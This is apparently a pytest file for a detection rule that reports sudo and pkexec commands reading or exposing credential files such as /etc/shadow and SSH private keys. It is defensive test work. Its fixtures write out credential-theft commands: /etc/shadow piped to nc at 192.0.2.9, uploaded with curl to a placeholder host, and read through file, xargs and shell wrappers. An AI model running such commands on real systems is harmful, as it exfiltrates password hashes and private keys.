"""host.privilege_broker_credential_args: sudo and pkexec log the command they decide on; a command whose arguments
name a credential store is reported, from the broker's own line, on hosts with no process auditing."""
from datetime import UTC, datetime, timedelta

import pytest

from romulus.detect.privilege_brokers import (
    BROKER_CREDENTIAL_ROUTINE,
    PrivilegeBrokerCredentialArgs,
    broker_credential_class,
)
from romulus.evidence.typed import Outcome
from tests.test_linux_text_breadth import one

T0 = datetime(2026, 11, 9, 12, tzinfo=UTC)
_n = 0


def sudo(command, *, actor="alice", target="root", tty="pts/0", pwd="/home/alice", reason=None, shape="journal",
         offset=0, host="app01"):
    global _n
    _n += 1
    head = f"{actor} : {reason} ; " if reason else f"{actor} : "
    body = head + (f"TTY={tty} ; " if tty else "") + f"PWD={pwd} ; USER={target} ; COMMAND={command}"
    stamp = (T0 + timedelta(seconds=offset)).isoformat().replace("+00:00", "Z")
    return one(shape, "sudo", body, nid=f"bc-{_n}", stamp=stamp, host=host)


def judge(*events):
    rule = PrivilegeBrokerCredentialArgs()
    try:
        return rule, rule.consume(list(events))
    finally:
        rule.close_spill()


@pytest.mark.parametrize("shape", ["journal", "journal-fields", "syslog", "raw"])
def test_an_interactive_sudo_read_of_the_hash_file_is_high_in_every_shipper_shape(shape):
    rule, [m] = judge(sudo("/usr/bin/cat /etc/shadow", shape=shape))
    assert (m.proposed_lane, m.severity) == ("high", "high")
    assert "sudo allowed 'alice' to run as 'root' the command '/usr/bin/cat /etc/shadow' from terminal pts/0" in m.claim
    assert "'cat' reads the files it is given" in m.claim and "the local password-hash file /etc/shadow" in m.claim
    assert "not that the command ran to completion or read the file" in m.claim
    assert m.attack == ("T1003.008",)
    assert {p.field for p in m.predicate} >= {"auth.service", "user.name", "sudo.command", "process.tty"}
    assert rule.missing_required == 0


@pytest.mark.parametrize("command, technique", [
    ("/usr/bin/less /root/.ssh/id_ed25519", "T1552.004"),
    ("/bin/cp /etc/ssh/ssh_host_rsa_key /tmp/k", "T1552.004"),
    ("/usr/bin/grep root /etc/gshadow", "T1003.008"),
    ("/usr/bin/base64 -w0 /etc/shadow-", "T1003.008"),
    ("/bin/dd if=/etc/shadow of=/dev/shm/s", "T1003.008"),
    ("/bin/sh -c cat /etc/shadow | nc 192.0.2.9 4444", "T1003.008"),
    ("/usr/bin/env LANG=C timeout 5 /usr/bin/head -n 3 /etc/shadow", "T1003.008"),
])
def test_reads_of_hash_files_and_private_keys_through_readers_wrappers_and_scripts(command, technique):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "high" and technique in m.attack


@pytest.mark.parametrize("command", [
    "/usr/bin/tee /etc/sudoers.d/x",                         # a write destination
    "/usr/bin/install -m 600 k /root/.ssh/id_rsa",
    "/usr/bin/rsync -a keys/ /root/.ssh/",
    "/bin/tar xzf b.tgz -C /root/.ssh",
    "/bin/tar czf /tmp/k.tgz /home/bob/.ssh",                # an archiver may read or write: named, not read
    "/usr/bin/curl -o /etc/ssl/private/s.key https://pki.example.test/s.key",
    "/usr/bin/openssl genrsa -out /etc/ssl/private/s.key 2048",
])
def test_programs_that_may_write_their_operands_only_name_them_as_leads(command):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "lead" and "a program not known here to read its arguments" in m.claim


def test_a_copy_onto_a_key_path_is_a_write_and_never_a_joined_path():
    _rule, out = judge(sudo("/bin/cp /tmp/a /root/.ssh/id_rsa"))
    assert out == []


def test_two_credential_reads_in_one_command_name_the_other():
    _rule, [m] = judge(sudo("/usr/bin/cat /etc/shadow /root/.ssh/id_rsa"))
    assert "also name 1 other credential path(s): ['/root/.ssh/id_rsa']" in m.claim


@pytest.mark.parametrize("command, reported", [
    ("/bin/chmod 644 /etc/shadow", True), ("/bin/chmod o+r /root/.ssh/id_rsa", True), ("/bin/chmod a+rw /etc/gshadow", True),
    ("/bin/chmod 600 /root/.ssh/id_rsa", False), ("/bin/chmod 640 /etc/shadow", False), ("/bin/chmod g+r /etc/shadow", False),
    ("/bin/chmod 644 /etc/ssh/ssh_host_rsa_key.pub", False), ("/bin/chmod 644 /etc/sudoers", False),
])
def test_making_the_hash_files_or_a_key_world_readable_is_a_lead(command, reported):
    _rule, out = judge(sudo(command))
    assert bool(out) is reported
    if reported:
        assert out[0].proposed_lane == "lead" and "readable by every account" in out[0].claim


def test_a_relative_operand_is_placed_with_the_logged_working_directory():
    _rule, [m] = judge(sudo("/usr/bin/cat shadow", pwd="/etc"))
    assert m.proposed_lane == "high" and "/etc/shadow" in m.claim


def test_a_redirect_into_a_shell_script_is_a_read():
    _rule, [m] = judge(sudo("/bin/bash -c base64 < /etc/shadow"))
    assert m.proposed_lane == "high"


@pytest.mark.parametrize("command, technique, description", [
    ("/usr/bin/cat /home/bob/.aws/credentials", "T1552.001", "AWS credentials"),
    ("/usr/bin/cp /home/bob/Documents/vault.kdbx /tmp/", "T1555.005", "password-manager vault"),
    ("/usr/bin/sqlite3 /home/bob/.config/google-chrome/Default/Login Data", "T1555.003", "saved-login store"),
    ("/usr/bin/cat /etc/sudoers", "T1548.003", "sudoers policy"),
    ("/usr/bin/cat /home/bob/.config/gcloud/application_default_credentials.json", "T1552.001", "cloud SDK"),
])
def test_other_credential_stores_are_leads(command, technique, description):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "lead" and technique in m.attack and description in m.claim


def test_without_a_terminal_a_hash_read_is_a_lead_but_a_web_account_is_high():
    _rule, [m] = judge(sudo("/usr/bin/cat /etc/shadow", tty=None))
    assert m.proposed_lane == "lead" and "without a terminal" in m.claim
    _rule, [m] = judge(sudo("/usr/bin/cat /etc/shadow", tty=None, actor="www-data", pwd="/var/www"))
    assert m.proposed_lane == "high" and "'www-data' is a web-service account" in m.claim


def test_a_program_not_known_to_read_its_arguments_is_a_lead_worded_as_naming():
    _rule, [m] = judge(sudo("/opt/tools/collect /etc/shadow"))
    assert m.proposed_lane == "lead"
    assert "An argument of 'collect', a program not known here to read its arguments, names" in m.claim
    _rule, [m] = judge(sudo("/usr/bin/curl -F f=@/etc/shadow https://upload.example.test/"))
    assert m.proposed_lane == "high" and "'curl' reads the files it is given" in m.claim


def test_a_refused_read_is_a_lead_naming_the_reason():
    _rule, [m] = judge(sudo("/usr/bin/cat /etc/shadow", reason="user NOT in sudoers"))
    assert m.proposed_lane == "lead" and "sudo refused (user NOT in sudoers) 'alice'" in m.claim


@pytest.mark.parametrize("command", [
    "/bin/ls -l /etc/shadow",                       # metadata, not contents
    "/bin/chmod 640 /etc/shadow",
    "/usr/bin/stat /root/.ssh/id_rsa",
    "/usr/bin/grep shadow /var/log/auth.log",       # the name in a search pattern
    "/usr/bin/grep -r /etc/shadow /var/log",        # ... and as the pattern of a recursive search
    "/usr/bin/dpkg -S /etc/shadow",                 # a package query
    "/usr/bin/rpm -qf /etc/shadow",
    "/usr/sbin/visudo",
    "/usr/sbin/visudo -cf /etc/sudoers",            # the sanctioned sudoers editor and checker
    "/usr/sbin/vipw -s",
    "/usr/bin/passwd bob",
    "/usr/sbin/chpasswd",
    "/usr/bin/ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key",
    "/sbin/auditctl -w /etc/shadow -p r -k shadow", # an audit watch on the file
    "/sbin/ausearch -f /etc/shadow",                # an analyst's audit-log search
    "/bin/echo /etc/shadow",                        # the name in echoed text
    "/usr/bin/cat /etc/ssh/ssh_host_rsa_key.pub",   # a public key
    "/usr/bin/cat /home/alice/notes/shadow.txt",    # the word in another file's name
    "/usr/bin/apt install keepassxc",               # a password manager in a package list
    "/usr/bin/cat /root/.ssh/authorized_keys /root/.ssh/known_hosts",
])
def test_hard_benign_lookalikes_are_not_reported(command):
    rule, matches = judge(sudo(command))
    assert matches == [] and rule.missing_required == 0


def test_routine_tools_are_documented():
    assert {"visudo", "vipw", "passwd", "dpkg", "rpm", "ls", "auditctl", "ssh-keygen"} <= BROKER_CREDENTIAL_ROUTINE
    assert broker_credential_class("/etc/passwd") is None
    assert broker_credential_class("/etc/sudoers.d/90-cloud-init-users")[0] == "T1548.003"


def test_a_pkexec_command_is_read_the_same_way():
    line = ("alice: Executing command [USER=root] [TTY=/dev/pts/1] [CWD=/home/alice] "
            "[COMMAND=/usr/bin/cat /etc/shadow]")
    event = one("journal", "pkexec", line, nid="pk-1")
    _rule, [m] = judge(event)
    assert m.proposed_lane == "high" and "pkexec allowed 'alice'" in m.claim


def test_retries_fold_into_one_finding_with_their_count():
    rule = PrivilegeBrokerCredentialArgs()
    try:
        first = rule.consume([sudo("/usr/bin/cat /etc/shadow", offset=i) for i in range(3)])
        later = rule.consume([sudo("/usr/bin/cat /etc/shadow", offset=3600)])   # the next partition's first second
    finally:
        rule.close_spill()
    assert len(first) == 1 and later[0].group_key == first[0].group_key
    assert later[0].aggregate_summary["count"] == 4


def test_missing_command_and_unknown_outcome_are_never_a_clean_no_match():
    unrecorded = sudo("/usr/bin/cat /etc/shadow")
    del unrecorded.fields["sudo.command"]
    unknown = sudo("/usr/bin/cat /etc/shadow")
    unknown.outcome = Outcome.unknown
    rule, matches = judge(unrecorded, unknown)
    assert rule.missing_required == 2
    assert [m.proposed_lane for m in matches] == ["lead"]
    assert "with an unknown decision" in matches[0].claim


def test_su_and_other_records_are_out_of_scope():
    su = one("journal", "su", "FAILED SU (to root) alice on pts/0", nid="su-1")
    rule, matches = judge(su)
    assert matches == [] and rule.missing_required == 0


def test_claims_cite_what_they_state():
    from tests.test_claim_citations import clean
    _rule, matches = judge(sudo("/usr/bin/cat /etc/shadow /root/.ssh/id_rsa"), sudo("/opt/x/run /etc/shadow"))
    clean(matches)


def test_many_routine_sudo_lines_give_nothing_but_the_reads():
    """A fleet's day of routine sudo: package updates, service restarts, log reads, permission fixes. Only the two
    credential reads are reported, each folded to one finding however often it repeats."""
    from romulus.evidence.typed import RawRef, TypedEvent, fv
    template = sudo("/usr/bin/systemctl restart nginx")
    routine = ["/usr/bin/apt-get -y upgrade", "/usr/bin/systemctl restart nginx", "/usr/bin/tail -n 50 /var/log/syslog",
               "/bin/chmod 600 /root/.ssh/id_rsa", "/usr/bin/journalctl -u ssh", "/usr/bin/dpkg -S /etc/shadow"]
    rule = PrivilegeBrokerCredentialArgs()
    out = []
    try:
        for batch in range(20):
            events = []
            for i in range(2_500):
                n = batch * 2_500 + i
                command = routine[n % len(routine)]
                if n % 9_973 == 0:
                    command = "/usr/bin/cat /etc/shadow" if n % 2 else "/usr/bin/cp /root/.ssh/id_rsa /tmp/k"
                fields = {**template.fields, "sudo.command": fv(command, f"bulk{n}:sudo.command")}
                events.append(TypedEvent(id=f"bulk{n}", family="privilege_use", ts=T0 + timedelta(seconds=n),
                                         host="app01", outcome=Outcome.success, fields=fields,
                                         raw=[RawRef(target="fx", native_id=f"bulk{n}")], normalizer="fixture"))
            out += rule.consume(events)
    finally:
        rule.close_spill()
    assert {m.group_key for m in out} == {out[0].group_key, out[-1].group_key} and len({m.group_key for m in out}) == 2
    assert {("shadow" in m.claim, "id_rsa" in m.claim) for m in out} == {(True, False), (False, True)}
    assert rule.evaluated == 50_000


@pytest.mark.parametrize("command, path", [
    ("/usr/bin/cat /root/.aws/credentials /etc/shadow", "/etc/shadow"),
    ("/usr/bin/cat /etc/sudoers /etc/shadow", "/etc/shadow"),
    ("/bin/sh -c tar czf /tmp/a.tgz /root/.ssh; cat /etc/shadow", "/etc/shadow"),
    ("/usr/bin/cat /root/.ssh/id_rsa.pub /root/.ssh/id_rsa", "/root/.ssh/id_rsa"),
])
def test_the_strongest_named_store_decides_whatever_the_argument_order(command, path):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "high" and m.severity == "high"
    assert "'cat' reads the files it is given, and its arguments name" in m.claim and path in m.claim


@pytest.mark.parametrize("command", [
    "/bin/bash -c cat /etc/shadow|base64",
    "/bin/bash -c cat /etc/shadow;id",
    "/bin/bash -c cat /etc/shadow>/tmp/s",
    "/bin/bash -c cat</etc/shadow",
    "/bin/bash -c base64</etc/shadow|nc 192.0.2.9 80",
    "/bin/bash -c 'cat /etc/shadow'",
    "/usr/bin/env -u FOO /usr/bin/cat /etc/shadow",
    "/usr/bin/nice -n 10 cat /etc/shadow",
    "/usr/bin/timeout -s KILL 5 cat /etc/shadow",
    "/usr/bin/ionice -c 2 -n 0 cat /etc/shadow",
    "/bin/busybox cat /etc/shadow",
    "/bin/cat '/etc/shadow'",
])
def test_unspaced_shell_syntax_and_wrapper_option_values_are_read(command):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "high" and "/etc/shadow" in m.claim


# ---- file -f and xargs -a: reads through programs otherwise routine ------------------------------------------------
@pytest.mark.parametrize("command, path", [
    ("/usr/bin/file -f /etc/shadow", "/etc/shadow"),                                # GTFOBins file, file read
    ("/usr/bin/file --files-from=/etc/gshadow", "/etc/gshadow"),
    ("/usr/bin/file -bf /etc/shadow", "/etc/shadow"),                               # a grouped short option
    ("/usr/bin/xargs -a /etc/shadow -0", "/etc/shadow"),                            # GTFOBins xargs, file read
    ("/usr/bin/xargs --arg-file=/root/.ssh/id_rsa echo", "/root/.ssh/id_rsa"),
    ("/usr/bin/xargs -0a /etc/shadow", "/etc/shadow"),
])
def test_reads_through_file_and_xargs_are_high_from_a_terminal(command, path):
    rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "high" and m.severity == "high" and path in m.claim
    assert "reads the files it is given" in m.claim and rule.missing_required == 0


@pytest.mark.parametrize("command", [
    "/usr/bin/xargs -i cat /etc/shadow",
    "/usr/bin/xargs -l cat /etc/shadow",
    "/usr/bin/xargs -e cat /etc/shadow",
    "/usr/bin/xargs -iX cat /etc/shadow",
])
def test_xargs_options_whose_value_must_be_attached_never_swallow_the_command(command):
    rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "high" and "/etc/shadow" in m.claim


@pytest.mark.parametrize("command", [
    "/usr/bin/file /etc/shadow",                                        # file's own type check prints no lines
    "/usr/bin/xargs -a /tmp/hosts.txt ping -c1",
    "/usr/bin/grep -rE find.+-exec.+shadow /var/log",                   # an analyst's search for the technique
])
def test_file_and_xargs_lookalikes_are_not_reported(command):
    rule, matches = judge(sudo(command))
    assert matches == [] and rule.missing_required == 0


# ---- find is read as the routine program it is listed as (as before this change): its -exec commands are not
# expanded here, and a find in one statement never changes how another statement is read
@pytest.mark.parametrize("command, expected", [
    ("/usr/bin/find /etc -name shadow -exec cat {} +", None),
    ("/usr/bin/find /etc/shadow -exec cat {} ;", None),
    ("/bin/sh -c 'find /etc -name s* -exec echo {} \\; ; cat /etc/shadow'", "high"),   # a decoy find, then a read
    ("/bin/sh -c find /etc -name s* -exec echo {} ; ; cat /etc/shadow", "high"),
    ("/bin/sh -c find / -name x -prune -o -print ; cat /root/.ssh/id_rsa", "high"),
])
def test_find_lines_read_as_before(command, expected):
    rule, matches = judge(sudo(command))
    assert [m.proposed_lane for m in matches] == ([expected] if expected else [])
    assert rule.missing_required == 0


# ---- ownership, ACL and mode changes that open a credential file to another account -----------------------------
@pytest.mark.parametrize("command, path, phrase", [
    ("/bin/chown alice /etc/shadow", "/etc/shadow", "ownership to 'alice'"),
    ("/bin/chown alice:alice /etc/gshadow", "/etc/gshadow", "ownership to 'alice' and group ownership to 'alice'"),
    ("/bin/chown 1000 /etc/shadow", "/etc/shadow", "ownership to '1000'"),
    ("/bin/chown :users /etc/shadow", "/etc/shadow", "group ownership to 'users'"),
    ("/bin/chgrp alice /etc/shadow", "/etc/shadow", "group ownership to 'alice'"),
    ("/bin/chgrp -h users /etc/ssh/ssh_host_ed25519_key", "/etc/ssh/ssh_host_ed25519_key", "group ownership"),
    ("/bin/chown -R alice /etc", "/etc/shadow", "the /etc tree (recursively)"),
    ("/bin/chown --recursive bob /home/alice", "/home/alice/.ssh", "ownership to 'bob'"),
    ("/bin/chown bob /home/alice/.ssh/id_rsa", "/home/alice/.ssh/id_rsa", "ownership to 'bob'"),
    ("/bin/chown --reference=/tmp/mine /etc/shadow", "/etc/shadow", "the owner and group of /tmp/mine"),
    ("/usr/bin/setfacl -m u:alice:r /etc/shadow", "/etc/shadow", "read access for the account 'alice'"),
    ("/usr/bin/setfacl -m user:alice:4 /etc/shadow", "/etc/shadow", "read access for the account 'alice'"),
    ("/usr/bin/setfacl -mu:alice:r-- /etc/shadow", "/etc/shadow", "read access for the account 'alice'"),
    ("/usr/bin/setfacl --modify=g:staff:rw /etc/gshadow", "/etc/gshadow", "read and write access for the group"),
    ("/usr/bin/setfacl -Rm u:alice:rwx /etc", "/etc/shadow", "the /etc tree (recursively)"),
    ("/usr/bin/setfacl -m d:u:alice:r /etc/ssh", "/etc/ssh", "read access for the account 'alice'"),
    ("/usr/bin/setfacl --set u::rw,g::r,o::r /etc/shadow", "/etc/shadow", "read access for every account"),
    ("/usr/bin/setfacl -m o::r /etc/ssh/ssh_host_rsa_key", "/etc/ssh/ssh_host_rsa_key", "every account"),
    ("/usr/bin/setfacl -M /tmp/acl.txt /etc/shadow", "/etc/shadow", "from /tmp/acl.txt, which the record does not"),
    ("/bin/chmod o+w /etc/shadow", "/etc/shadow", "writable by every account"),
    ("/usr/bin/setfacl --set-file=/tmp/acl.txt /etc/shadow", "/etc/shadow", "from /tmp/acl.txt"),
    ("/bin/sh -c chown alice /etc/shadow && cat /etc/shadow", "/etc/shadow", "'cat' reads the files"),
])
def test_ownership_acl_and_mode_changes_that_open_a_credential_file_are_reported(command, path, phrase):
    rule, [m] = judge(sudo(command))
    assert path in m.claim and phrase in m.claim and rule.missing_required == 0
    assert m.proposed_lane == ("high" if "reads the files" in phrase else "lead")
    assert "T1222.002" in m.attack and m.severity == "high"


def test_a_sudoers_ownership_change_is_a_medium_lead():
    _rule, [m] = judge(sudo("/bin/chown alice /etc/sudoers.d/90-alice"))
    assert (m.proposed_lane, m.severity) == ("lead", "medium") and m.attack == ("T1548.003", "T1222.002")
    assert "ownership to 'alice'" in m.claim


@pytest.mark.parametrize("command", [
    "/bin/chown root:shadow /etc/shadow",                 # restoring the expected owner and group
    "/bin/chown root:root /etc/sudoers",
    "/bin/chown root.root /etc/sudoers",
    "/bin/chown 0:42 /etc/gshadow",
    "/bin/chgrp shadow /etc/shadow",
    "/bin/chgrp ssh_keys /etc/ssh/ssh_host_ecdsa_key",
    "/bin/chown -R alice:alice /home/alice/.ssh",         # a user's own key directory
    "/bin/chown alice /home/alice/.ssh/id_ed25519",
    "/bin/chown --reference=/etc/shadow /etc/shadow-",   # a backup given the real file's ownership
    "/bin/chown nginx /etc/ssl/private/site.key",        # a TLS key given to its service: not judged
    "/bin/chown -R alice /srv/app",
    "/bin/chown alice /etc",                              # the directory itself, not recursively
    "/usr/bin/setfacl -b /etc/shadow",                    # removing every ACL entry
    "/usr/bin/setfacl -x u:alice /etc/shadow",
    "/usr/bin/setfacl -X /tmp/acl.txt /etc/shadow",
    "/usr/bin/setfacl -m u:root:r /etc/shadow",
    "/usr/bin/setfacl -m g:shadow:r /etc/shadow",
    "/usr/bin/setfacl -m u:alice:--- /etc/shadow",        # an entry that grants nothing
    "/usr/bin/setfacl -m m::r /etc/shadow",
    "/usr/bin/setfacl --test -m u:alice:r /etc/shadow",
    "/usr/bin/setfacl -m u:alice:rw /srv/share/report.txt",
    "/usr/bin/getfacl /etc/shadow",
    "/bin/chmod 0640 /etc/shadow",
    "/bin/chmod g+w /etc/sudoers.d/x",
])
def test_routine_ownership_and_acl_administration_is_not_reported(command):
    rule, matches = judge(sudo(command))
    assert matches == [] and rule.missing_required == 0


def test_a_refused_ownership_change_is_a_lead_worded_as_refused():
    _rule, [m] = judge(sudo("/bin/chown alice /etc/shadow", reason="command not allowed"))
    assert m.proposed_lane == "lead" and "sudo refused (command not allowed)" in m.claim


def test_an_unknown_decision_on_an_access_change_is_a_positive_counted_as_incomplete():
    event = sudo("/usr/bin/setfacl -m u:alice:r /etc/shadow")
    event.outcome = Outcome.unknown
    rule, [m] = judge(event)
    assert m.proposed_lane == "lead" and rule.missing_required == 1


def test_access_changes_either_side_of_a_partition_boundary_fold_into_one_finding():
    rule = PrivilegeBrokerCredentialArgs()
    try:
        first = rule.consume([sudo("/usr/bin/setfacl -m u:alice:r /etc/shadow", offset=3599)])
        later = rule.consume([sudo("/usr/bin/setfacl -m u:alice:r /etc/shadow", offset=3600)])
    finally:
        rule.close_spill()
    assert len(first) == 1 and later[0].group_key == first[0].group_key
    assert later[0].aggregate_summary["count"] == 2 and later[0].proposed_lane == "lead"


@pytest.mark.parametrize("command, path", [
    ("/bin/chmod -R 777 /etc", "/etc/shadow"),
    ("/bin/chmod -R o+r /root", "/root/.ssh"),
    ("/bin/chmod --recursive a+rw /home/alice", "/home/alice/.ssh"),
])
def test_a_recursive_chmod_of_a_tree_holding_credentials_is_a_lead(command, path):
    _rule, [m] = judge(sudo(command))
    assert m.proposed_lane == "lead" and path in m.claim and "(recursively)" in m.claim and "T1222.002" in m.attack


@pytest.mark.parametrize("command", ["/bin/chmod -R 755 /srv/app", "/bin/chmod -R go-rwx /root",
                                     "/bin/chmod -R 700 /home/alice/.ssh"])
def test_a_recursive_chmod_that_opens_nothing_is_not_reported(command):
    assert judge(sudo(command))[1] == []


def _normalized(monkeypatch):
    """Counts the path normalizations a judgement makes: the parsers' work is linear in the command's words."""
    from romulus.detect import privilege_brokers as pb
    calls = [0]
    original = pb.normalize_path

    def counting(*args, **kwargs):
        calls[0] += 1
        return original(*args, **kwargs)
    monkeypatch.setattr(pb, "normalize_path", counting)
    return calls


KIB64 = 64 * 1024


def _long(head: str, word: str, tail: str = "") -> str:
    count = (KIB64 - len(head) - len(tail)) // (len(word) + 1)
    return f"{head} {' '.join([word] * count)} {tail}".strip()


@pytest.mark.parametrize("command", [
    # many ACL entries and many credential operands: each operand judged in constant work
    _long("/usr/bin/setfacl -m " + ",".join(f"u:user{i}:r" for i in range(2000)), "/etc/shadow"),
    _long("/usr/bin/setfacl -m u:alice:r", "/home/u/.ssh/id_rsa"),
    _long("/bin/chown -R bob", "/home/alice"),
    _long("/bin/chmod -R o+r", "/root"),
    _long("/usr/bin/cat", "/etc/shadow"),
    _long("/usr/bin/xargs", "-a /etc/shadow", "echo"),
    _long("/usr/bin/file", "-f /etc/shadow"),
    _long("/bin/sh -c", "cat /etc/shadow ;"),
], ids=["setfacl-entries", "setfacl-operands", "chown-recursive", "chmod-recursive", "cat", "xargs", "file",
        "shell-script"])
def test_a_64_kib_command_is_judged_with_work_linear_in_its_words(command, monkeypatch):
    import time
    calls = _normalized(monkeypatch)
    started = time.perf_counter()
    _rule, matches = judge(sudo(command))
    elapsed = time.perf_counter() - started
    words = len(command.split())
    assert len(command) <= KIB64 and len(matches) == 1
    assert calls[0] <= 4 * words + 10            # each word is placed a bounded number of times
    assert elapsed < 20                          # generous for a loaded machine; quadratic work took minutes


def test_many_acl_grants_are_worded_by_the_first_few_and_counted():
    entries = ",".join(f"u:user{i}:r" for i in range(50))
    _rule, [m] = judge(sudo(f"/usr/bin/setfacl -m {entries} /etc/shadow"))
    assert "read access for the account 'user0'" in m.claim and "and 45 more account(s)" in m.claim
